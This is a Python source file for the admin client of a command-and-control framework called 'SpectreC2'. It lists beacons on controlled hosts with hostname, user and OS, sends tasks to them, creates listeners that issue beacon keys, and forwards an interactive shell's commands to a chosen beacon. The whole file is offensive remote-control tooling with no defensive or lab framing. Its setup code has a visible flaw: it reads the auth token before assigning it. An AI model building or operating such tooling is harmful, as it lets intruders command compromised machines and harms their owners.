#!/usr/bin/env python3
"""
SpectreC2 — CLI Admin Client
"""
import json
import sys
import os
from urllib.request import Request, urlopen
from urllib.error import URLError

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))


class C2Client:
    def __init__(self, server_url: str, password: str):
        self.server = server_url.rstrip("/")
        self.token = self._auth(password)

    def _auth(self, password: str) -> str:
        r = self._post("/api/auth", {"password": password})
        t = r.get("token")
        if not t:
            print("[-] Authentication failed")
            sys.exit(1)
        print("[+] Authenticated")
        return t

    def _post(self, endpoint: str, data: dict) -> dict:
        url = f"{self.server}{endpoint}"
        body = json.dumps(data).encode()
        headers = {"Content-Type": "application/json"}
        if self.token:
            headers["X-Token"] = self.token
        try:
            resp = urlopen(Request(url, data=body, headers=headers), timeout=10)
            return json.loads(resp.read().decode())
        except URLError as e:
            return {"error": str(e)}
        except Exception as e:
            return {"error": str(e)}

    def _get(self, endpoint: str) -> dict:
        url = f"{self.server}{endpoint}"
        headers = {"X-Token": self.token} if self.token else {}
        try:
            resp = urlopen(Request(url, headers=headers), timeout=10)
            return json.loads(resp.read().decode())
        except Exception as e:
            return {"error": str(e)}

    def list_beacons(self):
        r = self._get("/api/beacons")
        beacons = r.get("beacons", [])
        if not beacons:
            print("[!] No active beacons")
            return
        print(f"\n  {'ID':<30} {'HOSTNAME':<20} {'USER':<15} {'OS':<20} {'LAST SEEN':<25}")
        print(f"  {'-'*30:<30} {'-'*20:<20} {'-'*15:<15} {'-'*20:<20} {'-'*25:<25}")
        for b in beacons:
            print(f"  {b['id']:<30} {b['hostname']:<20} {b['username']:<15} {b['os_info']:<20} {b['last_seen'][:19]:<25}")

    def send_task(self, beacon_id: str, command: str, args: str = ""):
        r = self._post("/api/task/create", {
            "beacon_id": beacon_id, "command": command, "args": args
        })
        if "task_id" in r:
            print(f"[>] Task {r['task_id']} sent to {beacon_id[:20]}")
        else:
            print(f"[-] {r.get('error', 'failed')}")

    def beacon_tasks(self, beacon_id: str):
        r = self._get(f"/api/beacons/{beacon_id}/tasks")
        tasks = r.get("tasks", [])
        if not tasks:
            print("[!] No tasks for this beacon")
            return
        for t in tasks:
            status = "✓" if t["status"] == "completed" else "✗" if t["status"] == "failed" else "⋯"
            print(f"  {status} {t['id']:<8} {t['command']:<12} {t.get('result','')[:60]}")

    def create_listener(self, name: str, port: int):
        r = self._post("/api/listener/create", {
            "name": name, "port": port
        })
        if "key" in r:
            print(f"[+] Listener '{name}' created")
            print(f"[+] Beacon key: {r['key'][:32]}...")
        else:
            print(f"[-] {r.get('error', 'failed')}")

    def shell(self, beacon_id: str):
        print(f"[*] Interactive shell to {beacon_id[:20]}")
        print("[*] Type 'exit' to quit\n")
        while True:
            try:
                cmd = input(f"c2@{beacon_id[:8]}> ").strip()
            except (EOFError, KeyboardInterrupt):
                print()
                break
            if not cmd:
                continue
            if cmd.lower() == "exit":
                break
            if cmd.lower() == "clear":
                os.system("cls" if os.name == "nt" else "clear")
                continue
            self.send_task(beacon_id, "shell", cmd)


def main():
    import argparse
    p = argparse.ArgumentParser(description="SpectreC2 Admin Client")
    p.add_argument("server", help="C2 server URL")
    p.add_argument("password", help="Admin password")
    args = p.parse_args()

    client = C2Client(args.server, args.password)

    print("\n  SpectreC2 Client — type 'help' for commands")
    while True:
        try:
            line = input("c2> ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            break
        if not line:
            continue
        parts = line.split()
        cmd = parts[0].lower()

        if cmd == "help":
            print("  beacons              List active beacons")
            print("  tasks <beacon_id>    List beacon tasks")
            print("  task <bid> <cmd> <a> Send task to beacon")
            print("  shell <beacon_id>    Interactive shell")
            print("  listener <n> <p>     Create listener")
            print("  clear                Clear screen")
            print("  exit                 Quit")
        elif cmd == "beacons":
            client.list_beacons()
        elif cmd == "tasks" and len(parts) >= 2:
            client.beacon_tasks(parts[1])
        elif cmd == "task" and len(parts) >= 3:
            args_str = " ".join(parts[3:])
            client.send_task(parts[1], parts[2], args_str)
        elif cmd == "shell" and len(parts) >= 2:
            client.shell(parts[1])
        elif cmd == "listener" and len(parts) >= 3:
            client.create_listener(parts[1], int(parts[2]))
        elif cmd == "clear":
            os.system("cls" if os.name == "nt" else "clear")
        elif cmd == "exit":
            break
        else:
            print(f"[!] Unknown command: {cmd}")


if __name__ == "__main__":
    main()
